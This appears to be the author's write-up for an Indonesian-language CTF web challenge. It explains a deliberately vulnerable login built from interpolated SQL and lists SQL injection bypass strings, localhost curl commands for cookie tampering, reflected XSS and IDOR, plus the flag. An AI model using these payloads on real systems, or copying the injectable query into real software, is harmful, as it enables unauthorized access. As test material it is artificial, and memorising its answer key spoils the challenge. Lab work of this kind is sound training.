# AUTHOR WRITEUP — Login Me

## Vulnerability
SQL Injection (Authentication Bypass)

## Why it exists
Vuln: f"SELECT ... WHERE username='{u}' AND password='{p}'" . DB di /tmp/app.db di-init tiap start. Flag bukan di DB tapi di file, ditampilkan jika role admin ter-select. Verify: POST username=' OR '1'='1' -- dengan password x. Juga: admin' --

## How to Reproduce (step-by-step)
1. Buka login page 2. Inject di username: `' OR '1'='1' -- ` atau `' OR 1=1 --` atau `admin' --` 3. Password bebas 4. Login → flag sebagai admin

## Example Payload
- Challenge 01: `curl http://localhost:8003/robots.txt` → `curl http://localhost:8003/internal-archive-2024`
- Challenge 02: `curl -c jar http://localhost:8003/login -d "username=guest&password=guest" && curl -b "role=admin; session=guest" http://localhost:8003/admin`
- Challenge 03: `curl -X POST http://localhost:8003/ -d "username=' OR '1'='1' --&password=x"`
- Challenge 04: `curl "http://localhost:8003/search?q=<script>alert(1)</script>"`
- Challenge 05: login lalu `curl -b "user=guest" "http://localhost:8003/profile?id=3"`

Flag: `OWL{sql1nj3ct10n_g03_brrr_bypass}` di `/app/flag.txt (ditampilkan setelah login sebagai admin via DB row)`

## How to Verify
```bash
docker compose up -d --build
curl http://localhost:8003/
# follow expected solution above, should contain OWL{
docker compose down
```

## Security Notes
- No privileged, no / mount, no docker.sock, non-root user `ctf`.
- Vuln isolated di app layer, bukan host.

